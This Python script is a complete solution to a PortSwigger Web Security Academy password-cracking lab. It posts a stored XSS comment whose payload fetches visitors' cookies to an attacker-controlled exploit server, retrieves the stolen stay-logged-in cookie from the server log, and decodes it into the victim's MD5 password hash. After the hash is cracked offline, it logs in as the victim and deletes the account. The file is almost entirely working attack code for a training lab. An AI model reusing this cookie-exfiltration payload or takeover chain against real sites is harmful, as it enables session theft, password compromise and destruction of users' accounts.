# python authentication_solution_11.py -t https://0adb003a04f39bc3813b3080009f00b5.web-security-academy.net/ -u wiener -p peter -vu carlos -as https://exploit-0af50099049c9b4e81a52fae01980024.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import base64
import hashlib
import urllib.parse


class AuthenticationExploit:
    def __init__(self, target_url, username, password, victim_username, attacker_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.victim_username = victim_username
        self.attacker_server = attacker_server.rstrip('/')
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        data = {
            "username": username,
            "password": password,
            "stay-logged-in": "on"
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
    
        return res

    def logout(self, follow_redirects=False):
        logout_url = f"{self.url}/logout"

        res = self.session.get(logout_url, follow_redirects=follow_redirects)
        
        return res


    def post_comment(self, follow_redirects=False):
        post_comment_url = f"{self.url}/post/comment"

        xss_payload = f"""<img src=x onerror="fetch('{self.attacker_server}?cookie=' + document.cookie)"/>"""

        data = {
            "postId": 7,
            "comment": f"{xss_payload}",
            "name": "test name",
            "email": "test@gmail.com",
            "website": "https://example.com"
        }

        res = self.session.post(post_comment_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /post/comment → {res.status_code}")
    
        return res

    def get_cookie_from_log_server(self, follow_redirects=False):
        attacker_log_server_url = f"{self.attacker_server}/log"

        res = self.session.get(attacker_log_server_url, follow_redirects=follow_redirects)
        print(f"[*] GET /log → {res.status_code}")
        print(f"[*] DEBUG: {res.text}")
        match = re.findall(r"(?<=/\?cookie=)[^\s]+", res.text)
        print(f"[-] DEBUG: {match}")
        url_decode_cookie = urllib.parse.unquote(match[0])
        print(f"[-] DEBUG: {url_decode_cookie}")

        stay_logged_in_cookie = url_decode_cookie.split(" ")[1].split("=")[1]
        print(f"[-] DEBUG stay-logged-in cookie:{stay_logged_in_cookie}")
        stay_logged_in_cookie_debase64 = base64.b64decode(stay_logged_in_cookie).decode()
        print(f"[-] DEBUG decode base64 stay-logged-in cookie:{stay_logged_in_cookie_debase64}")
        username = stay_logged_in_cookie_debase64.split(":")[0]
        print(f"[-] DEBUG username: {username}")
        md5_hash_password = stay_logged_in_cookie_debase64.split(":")[1]
        print(f"[-] DEBUG hash MD5 password: {md5_hash_password}")
        return md5_hash_password

    def delete_account(self, password, follow_redirects=False):
        delete_account_url = f"{self.url}/my-account/delete"

        data = {
            "password": password
        }

        res = self.session.post(delete_account_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /post/comment → {res.status_code}")

        return res

    
    def exploit(self):
        self.login(username=self.username, password=self.password)
        self.post_comment()
        self.get_cookie_from_log_server()
        self.logout()

        print("[+] Access this website to crack hash MD5 https://crackstation.net/")
        # [+] Input the password after crack hash MD5: onceuponatime
        password = input("[+] Input the password after crack hash MD5: ")
        self.login(self.victim_username, password=password)
        res = self.delete_account(password=password, follow_redirects=True)
        if "Congratulations, you solved the lab!" in res.text:
            print(f"[*] Solved lab!")

def main():
    parser = argparse.ArgumentParser(description="Lab: Offline password cracking")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-vu", "--victim-username", required=True, help="Victim username (carlos)")
    parser.add_argument("-as", "--attacker-server", required=True, help="Attacker server URL (e.g. http://exploit-xxx.exploit-server.net/exploit)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.username, args.password, args.victim_username, args.attacker_server, args.proxy)
    exploit_bot.exploit()

if __name__ == "__main__":
    main()